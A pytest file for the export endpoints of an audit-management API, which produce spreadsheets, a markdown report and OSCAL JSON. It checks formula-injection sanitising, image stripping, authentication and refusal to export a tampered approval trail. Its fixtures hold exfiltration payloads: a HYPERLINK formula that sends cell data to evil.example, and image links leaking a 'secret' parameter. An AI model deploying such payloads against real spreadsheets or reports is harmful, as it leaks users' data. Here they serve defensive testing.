"""Export endpoints: RACM / working papers .xlsx, report .md, OSCAL .json."""

import io
import json
import os
import sys
import uuid
from pathlib import Path
from typing import Any

import pytest
from fastapi.testclient import TestClient
from openpyxl import load_workbook

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from flow_builders import (  # type: ignore[import-not-found]
    make_papers,
    make_racm,
    make_report,
    make_verified_papers,
)

from api.exports import (
    RACM_HEADERS,
    WORKING_PAPER_HEADERS,
    sanitize_cell,
    sanitize_report,
)
from api.job_store import get_flow, remove_flow, set_flow
from swarm import session_manager
from swarm.audit_flow import AuditFlow
from swarm.demo import demo_final_report
from swarm.evidence import EvidenceAssuranceProtocol
from swarm.schema import WorkingPaperSchema
from swarm.state.repository import FlowRepository
from swarm.trail import append_entry, artifact_digest

AUTH = {"Authorization": "Bearer test-token"}
XLSX = "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
UNVERIFIED_QUOTES = "## Evidence Quotes Not Verified or Accepted by Override"
EVIL = '=HYPERLINK("http://evil.example/?"&A1,"click")'


@pytest.fixture
def client(monkeypatch, tmp_path):
    monkeypatch.setenv("API_AUTH_TOKEN", "test-token")
    monkeypatch.setattr(
        session_manager, "SESSIONS_PATH", str(tmp_path / "audit_sessions.json")
    )
    from api.main import app

    return TestClient(app)


def _session(status: str, *, racm=None, papers=None, report=None, cache=True) -> str:
    sid = str(uuid.uuid4())
    flow = AuditFlow(initial_status=status)
    flow.state.theme = "S3"
    if report:  # it rests on both, and so do their approvals
        racm, papers = racm or make_racm(), papers or make_papers()
    flow.state.racm_plan = racm
    flow.state.working_papers = papers
    flow.state.final_report = report
    gates = ["Gate 1 (Planning)"] + (["Gate 2 (Fieldwork)"] if report else [])
    if status == "COMPLETED":
        gates.append("Gate 3 (Reporting)")
    flow.state.approval_trail = [
        {
            "gate": gate,
            "human": "alice",
            "timestamp": "2026-01-01T00:00:00+00:00",
            "action": "gate_approval",
        }
        for gate in gates
    ]
    session_manager.save_session(sid, "S3 audit", "ctx")
    FlowRepository().save(sid, flow)
    if cache:
        set_flow(sid, flow)
    else:
        remove_flow(sid)
    return sid


def _open(content: bytes):
    return load_workbook(io.BytesIO(content))


def _rows(ws) -> list[list[Any]]:
    return [list(r) for r in ws.iter_rows(values_only=True)]


class TestSanitizeCell:
    @pytest.mark.parametrize("prefix", ["=", "+", "-", "@", "\t", "\r"])
    def test_formula_prefixes_neutralised(self, prefix):
        assert sanitize_cell(prefix + "1+1") == "'" + prefix + "1+1"

    def test_plain_text_untouched(self):
        assert sanitize_cell("CTRL-01") == "CTRL-01"
        assert sanitize_cell(None) == ""

    def test_illegal_xml_characters_stripped(self):
        assert sanitize_cell("a\x00b\x07c") == "abc"


def test_sanitize_report_strips_images():
    text = "ok ![x](http://evil/?d=secret) <IMG src='http://evil'> ![y][ref]"
    out = sanitize_report(text)
    assert "evil" not in out
    assert out.count("[Image removed for security]") == 3


class TestRacmExport:
    def test_headers_rows_and_injection(self, client):
        racm = make_racm()
        racm.risks[0].controls[0].description = EVIL
        racm.risks[0].description = "@SUM(1,2)"
        sid = _session("WAITING_HUMAN_GATE_1", racm=racm)

        r = client.get(f"/api/sessions/{sid}/export/racm.xlsx", headers=AUTH)
        assert r.status_code == 200
        assert r.headers["content-type"] == XLSX
        assert r.headers["content-disposition"] == (
            f'attachment; filename="racm-{sid[:8]}.xlsx"'
        )

        wb = _open(r.content)
        assert wb.sheetnames == ["Controls", "Export Info"]
        rows = _rows(wb["Controls"])
        assert rows[0] == RACM_HEADERS
        row = dict(zip(RACM_HEADERS, rows[1]))
        assert row["Risk ID"] == "RISK-01"
        assert row["Control ID"] == "CTRL-01"
        assert row["Control Description"] == "'" + EVIL
        assert row["Risk Description"] == "'@SUM(1,2)"
        assert "Inspect policy (Expect: OK)" in row["ToD Steps"]
        assert row["Substantive Steps"]  # substantive steps included
        # Control attributes and test design.
        assert row["Control Owner"] == "Cloud Platform Lead"
        assert row["Frequency"] == "Continuous"
        assert row["Nature"] == "Automated"
        assert row["Type"] == "Preventive"
        assert row["Key Control"] == "Yes"
        assert row["Assertions / Objectives"] == "Confidentiality"
        assert row["Population Source"] == "All S3 buckets"
        assert row["Population Completeness"] == "Agree to console count"
        assert row["Sample Size"] == "1"
        assert row["Sampling Method"] == "Test of one"
        assert row["Period of Reliance"] == "FY2026"
        # No cell is stored as a formula.
        for row in wb["Controls"].iter_rows():
            for cell in row:
                assert cell.data_type != "f"

        info = dict(_rows(wb["Export Info"])[1:])
        assert info["Planning artifact"] == "Awaiting human approval at Gate 1"

    def test_rejected_draft_is_labelled(self, client):
        sid = _session("QA_REJECTED_PHASE_1", racm=make_racm())
        r = client.get(f"/api/sessions/{sid}/export/racm.xlsx", headers=AUTH)
        info = dict(_rows(_open(r.content)["Export Info"])[1:])
        assert info["Planning artifact"].startswith("DRAFT REJECTED BY QA")

    def test_loads_from_disk_when_not_cached(self, client):
        sid = _session("WAITING_HUMAN_GATE_2", racm=make_racm(), cache=False)
        r = client.get(f"/api/sessions/{sid}/export/racm.xlsx", headers=AUTH)
        assert r.status_code == 200
        info = dict(_rows(_open(r.content)["Export Info"])[1:])
        assert info["Planning artifact"] == "Approved at Gate 1"
        # A download does not cache the flow as a side effect.
        assert get_flow(sid) is None


class TestWorkingPapersExport:
    def test_headers_rows_and_injection(self, client):
        papers = make_papers()
        papers.findings[0].exact_quote_from_evidence = "-2+3"
        papers.findings[0].test_conclusion = EVIL
        sid = _session("WAITING_HUMAN_GATE_2", racm=make_racm(), papers=papers)

        r = client.get(f"/api/sessions/{sid}/export/working-papers.xlsx", headers=AUTH)
        assert r.status_code == 200
        assert r.headers["content-type"] == XLSX
        assert "working-papers-" in r.headers["content-disposition"]
        rows = _rows(_open(r.content)["Findings"])
        assert rows[0] == WORKING_PAPER_HEADERS
        row = dict(zip(WORKING_PAPER_HEADERS, rows[1]))
        assert row["Control ID"] == "CTRL-01"
        assert row["ToD Conclusion"] == "Effective"
        assert row["ToE Conclusion"] == "Effective"
        assert row["Result"] == "No exception"
        assert row["Preliminary Deficiency"] == "No"
        assert row["Conclusion"] == "'" + EVIL
        assert row["Evidence Quote"] == "'-2+3"
        assert row["Vault ID"] == "vault-abc123"
        assert row["Quote Verified in Vault"] == "No"  # not a real vault record

    def test_not_tested_and_legacy_findings(self, client):
        papers = WorkingPaperSchema.model_validate(
            {
                "theme": "S3",
                "findings": [
                    {
                        "control_id": "CTRL-09",
                        "tod_conclusion": "Not tested",
                        "toe_conclusion": "Not tested",
                        "test_conclusion": "No tool covers this control.",
                    },
                    {
                        "control_id": "CTRL-01",
                        "vault_id_reference": "vault-old",
                        "exact_quote_from_evidence": "BlockPublicAcls: false",
                        "test_conclusion": "Old-format finding.",
                        "severity": "Significant Deficiency",
                    },
                ],
            }
        )
        sid = _session("WAITING_HUMAN_GATE_2", racm=make_racm(), papers=papers)
        r = client.get(f"/api/sessions/{sid}/export/working-papers.xlsx", headers=AUTH)
        wb = _open(r.content)
        rows = [dict(zip(WORKING_PAPER_HEADERS, x)) for x in _rows(wb["Findings"])[1:]]
        assert rows[0]["Result"] == "Not tested"
        assert rows[0]["Quote Verified in Vault"] == "n/a (no evidence)"
        assert rows[1]["Result"] == "Exception"
        assert rows[1]["Preliminary Deficiency"] == "Yes"
        assert rows[1]["Legacy Severity"] == "Significant Deficiency"
        notes = [v for k, v in _rows(wb["Export Info"])[1:] if k == "Note"]
        assert any("Legacy Severity" in n for n in notes)

    def test_404_before_fieldwork(self, client):
        sid = _session("WAITING_HUMAN_GATE_1", racm=make_racm())
        r = client.get(f"/api/sessions/{sid}/export/working-papers.xlsx", headers=AUTH)
        assert r.status_code == 404


class TestReportExport:
    def test_markdown(self, client):
        report = make_report()
        report.detailed_report = "See ![x](http://evil.example/?q=1)"
        sid = _session(
            "COMPLETED", racm=make_racm(), papers=make_papers(), report=report
        )
        r = client.get(f"/api/sessions/{sid}/export/report.md", headers=AUTH)
        assert r.status_code == 200
        assert r.headers["content-type"] == "text/markdown; charset=utf-8"
        assert f'filename="report-{sid[:8]}.md"' in r.headers["content-disposition"]
        body = r.text
        assert body.startswith("# GRC Audit Report — S3 audit")
        assert "Approved at Gate 3" in body
        assert "## Executive Summary\n\nNo exceptions." in body
        assert "evil.example" not in body
        assert "**Gate 1 (Planning)** — alice" in body

    def test_deficiency_evaluation_section(self, client):
        report = demo_final_report("S3")
        report.deficiency_evaluations[0].rationale = "A | B ![x](http://evil.example/)"
        sid = _session("WAITING_HUMAN_GATE_3", report=report)
        body = client.get(f"/api/sessions/{sid}/export/report.md", headers=AUTH).text
        assert "## Deficiency Evaluation (proposed)" in body
        assert "for the auditor's judgement at Gate 3. Scale: Risk rating." in body
        row = next(line for line in body.splitlines() if line.startswith("| DEF-01"))
        assert "| CTRL-02 | RISK-02 | High | Medium | Medium |" in row
        assert "A \\| B" in row  # a pipe in model text cannot break the table
        assert "evil.example" not in body
        assert body.index("## Deficiency Evaluation") < body.index("## Approval Trail")

    def test_report_without_evaluations_says_so(self, client):
        report = make_report().model_copy(update={"deficiency_scale": None})
        sid = _session("COMPLETED", report=report)
        body = client.get(f"/api/sessions/{sid}/export/report.md", headers=AUTH).text
        assert "No deficiencies were proposed." in body
        assert "was approved at Gate 3 (see Approval Trail)" in body
        assert "Scale: not stated." in body

    def test_rejected_report_is_labelled(self, client):
        sid = _session("QA_REJECTED_PHASE_3", report=make_report())
        body = client.get(f"/api/sessions/{sid}/export/report.md", headers=AUTH).text
        assert "DRAFT REJECTED BY QA" in body

    def test_unverified_quotes_have_one_line_per_control(self, client):
        papers = make_verified_papers()
        sid = _session(
            "QA_REJECTED_PHASE_2",
            racm=make_racm(),
            papers=papers,
            report=make_report(),
        )

        def lines() -> list[str]:
            r = client.get(f"/api/sessions/{sid}/export/report.md", headers=AUTH)
            assert r.status_code == 200
            if UNVERIFIED_QUOTES not in r.text:
                return []
            section = r.text.split(UNVERIFIED_QUOTES)[1].split("\n## ")[0]
            return [line for line in section.splitlines() if line.startswith("- ")]

        assert lines() == []
        record = Path(EvidenceAssuranceProtocol._evidence_dir()) / (
            papers.findings[0].vault_id_reference + ".json"
        )
        away = record.rename(record.with_suffix(".away"))
        missing = "the evidence quote is missing or does not verify in the vault"
        assert lines() == [f"- **CTRL-01** — {missing}."]

        flow = get_flow(sid)
        assert flow is not None
        flow.override_qa_rejection(2, "sam", "Seen on screen with the owner.")
        assert lines() == [
            f"- **CTRL-01** — {missing}; it was accepted by QA override "
            "(see Approval Trail)."
        ]

        away.rename(record)
        (line,) = lines()
        assert "did not verify when the fieldwork was accepted by QA override" in line
        assert "it verifies now" in line

    def test_unreadable_papers_are_not_passed_over(self, client):
        sid = _session("COMPLETED", racm=make_racm(), report=make_report(), cache=False)
        data = session_manager.get_session(sid)
        assert data is not None
        snapshot = data["state_snapshot"]
        snapshot["working_papers"] = {"findings": "not a list"}
        session_manager.update_session(sid, state_snapshot=snapshot)
        verified = client.get(f"/api/sessions/{sid}/trail/verify", headers=AUTH)
        assert verified.json()["status"] == "legacy_unchained"
        body = client.get(f"/api/sessions/{sid}/export/report.md", headers=AUTH).text
        assert "Trail verification at export: legacy_unchained" in body
        assert (
            f"{UNVERIFIED_QUOTES}\n\nThe working papers could not be read, so no "
            "evidence quote was checked.\n" in body
        )

    def test_404_without_report(self, client):
        sid = _session("WAITING_HUMAN_GATE_2", papers=make_papers())
        r = client.get(f"/api/sessions/{sid}/export/report.md", headers=AUTH)
        assert r.status_code == 404


class TestOscalExport:
    """Envelope only; conformance is in tests/test_oscal_ar.py."""

    def test_json(self, client):
        sid = _session(
            "COMPLETED",
            papers=make_papers(),
            report=demo_final_report("S3"),
        )
        r = client.get(f"/api/sessions/{sid}/export/oscal.json", headers=AUTH)
        assert r.status_code == 200
        assert r.headers["content-type"] == "application/json"
        data = json.loads(r.content)
        assert set(data) == {"assessment-results"}
        assert data["assessment-results"]["results"][0]["observations"]

    def test_report_without_model_oscal_still_exports(self, client):
        sid = _session("COMPLETED", papers=make_papers(), report=make_report())
        r = client.get(f"/api/sessions/{sid}/export/oscal.json", headers=AUTH)
        assert r.status_code == 200

    def test_404_without_report(self, client):
        sid = _session("WAITING_HUMAN_GATE_2", papers=make_papers())
        r = client.get(f"/api/sessions/{sid}/export/oscal.json", headers=AUTH)
        assert r.status_code == 404


class TestAccess:
    @pytest.mark.parametrize(
        "path", ["racm.xlsx", "working-papers.xlsx", "report.md", "oscal.json"]
    )
    def test_requires_auth(self, client, path):
        sid = _session("COMPLETED", racm=make_racm())
        r = client.get(f"/api/sessions/{sid}/export/{path}")
        assert r.status_code == 401

    def test_unknown_session_404(self, client):
        r = client.get("/api/sessions/nope/export/racm.xlsx", headers=AUTH)
        assert r.status_code == 404


# ── Trail verification at export ────────────────────────────────────────────

ALL_EXPORTS = [
    "racm.xlsx",
    "working-papers.xlsx",
    "report.md",
    "oscal.json",
    "evidence.zip",
]


def _chained_session(*, cache: bool = True) -> tuple[str, AuditFlow]:
    """A completed session whose trail is hash-chained and anchored."""
    sid = str(uuid.uuid4())
    flow = AuditFlow(initial_status="COMPLETED")
    flow.state.theme = "S3"
    flow.state.racm_plan = make_racm()
    flow.state.working_papers = make_papers()
    flow.state.final_report = demo_final_report("S3")
    gates = ("Gate 1 (Planning)", "Gate 2 (Fieldwork)", "Gate 3 (Reporting)")
    report = {
        "artifact": "final_report",
        "artifact_digest": artifact_digest(flow.state.final_report),
    }
    for i, gate in enumerate(gates, 1):
        append_entry(
            flow.state.approval_trail,
            {
                "gate": gate,
                "human": "alice",
                "timestamp": f"2026-01-0{i}T00:00:00+00:00",
                "action": "gate_approval",
                **(report if i == 3 else {}),
            },
        )
    session_manager.save_session(sid, "S3 audit", "ctx")
    FlowRepository().save(sid, flow)
    anchor = session_manager.get_trail_anchor(sid)
    assert anchor is not None and anchor["count"] == 3
    if cache:
        set_flow(sid, flow)
    else:
        remove_flow(sid)
    return sid, flow


class TestTrailVerificationAtExport:
    def test_report_states_trail_status(self, client):
        sid, _ = _chained_session()
        r = client.get(f"/api/sessions/{sid}/export/report.md", headers=AUTH)
        assert r.status_code == 200
        text = r.text
        trail_section = text.split("## Approval Trail", 1)[1]
        assert trail_section.lstrip().startswith("> Trail verification at export: ok")

    def test_legacy_trail_exports_with_its_status(self, client):
        sid = _session("COMPLETED", papers=make_papers(), report=make_report())
        r = client.get(f"/api/sessions/{sid}/export/report.md", headers=AUTH)
        assert r.status_code == 200
        assert "Trail verification at export: legacy_unchained" in r.text

    def test_oscal_carries_status_prop_and_stays_schema_valid(self, client):
        from test_oscal_ar import (  # type: ignore[import-not-found]
            _FORMATS,
            SCHEMA_PATH,
            _OscalValidator,
            assert_valid,
        )

        sid, _ = _chained_session()
        r = client.get(f"/api/sessions/{sid}/export/oscal.json", headers=AUTH)
        assert r.status_code == 200
        document = json.loads(r.content)
        props = document["assessment-results"]["results"][0]["props"]
        status = [p for p in props if p["name"] == "trail-verification-status"]
        assert [p["value"] for p in status] == ["ok"]
        schema = json.loads(SCHEMA_PATH.read_text(encoding="utf-8"))
        assert_valid(_OscalValidator(schema, format_checker=_FORMATS), document)

    @pytest.mark.parametrize("path", ALL_EXPORTS)
    def test_edited_trail_entry_refuses_export(self, client, path):
        sid, flow = _chained_session()
        flow.state.approval_trail[1]["human"] = "mallory"
        r = client.get(f"/api/sessions/{sid}/export/{path}", headers=AUTH)
        assert r.status_code == 409
        assert "broken" in r.json()["detail"]

    @pytest.mark.parametrize("path", ALL_EXPORTS)
    def test_truncated_then_extended_trail_refuses_export(self, client, path):
        """Adversarial: drop the last entry on disk, append a fresh one, save."""
        sid, flow = _chained_session(cache=False)
        forged = [dict(e) for e in flow.state.approval_trail[:2]]
        append_entry(
            forged,
            {
                "gate": "Note 3",
                "human": "mallory",
                "timestamp": "2026-01-03T00:00:00+00:00",
                "action": "note",
            },
        )
        data = session_manager._load()  # save() refuses such a trail
        data[sid]["state_snapshot"]["approval_trail"] = forged
        session_manager._save(data)
        r = client.get(f"/api/sessions/{sid}/export/{path}", headers=AUTH)
        assert r.status_code == 409
        assert "anchor_mismatch" in r.json()["detail"]

    def test_approved_artifact_changed_refuses_export(self, client):
        sid, flow = _chained_session()
        ok = client.get(f"/api/sessions/{sid}/export/report.md", headers=AUTH)
        assert ok.status_code == 200
        flow.state.final_report = make_report()
        r = client.get(f"/api/sessions/{sid}/export/report.md", headers=AUTH)
        assert r.status_code == 409
        assert "artifact_changed" in r.json()["detail"]

    def test_report_markdown_renders_trail_verification_directly(self):
        from api.exports import ExportContext, report_markdown

        report = make_report()
        report.detailed_report = "Body mentioning\n\n## Approval Trail\n\nin text."
        ctx = ExportContext("sess-1234", "S3 audit", "COMPLETED")
        trail = [
            {
                "gate": "Gate 1 (Planning)",
                "human": "alice",
                "timestamp": "2026-01-01T00:00:00+00:00",
                "action": "gate_approval",
            }
        ]
        md = report_markdown(
            report,
            trail,
            ctx,
            trail_verification={"status": "ok", "detail": "1 entry verified"},
        )
        _, approval_section = md.rsplit("\n## Approval Trail\n\n", 1)
        assert approval_section.startswith(
            "> Trail verification at export: ok (1 entry verified)\n\n"
            "- **Gate 1 (Planning)** — alice"
        )
        md_without = report_markdown(report, trail, ctx)
        assert "Trail verification at export:" not in md_without
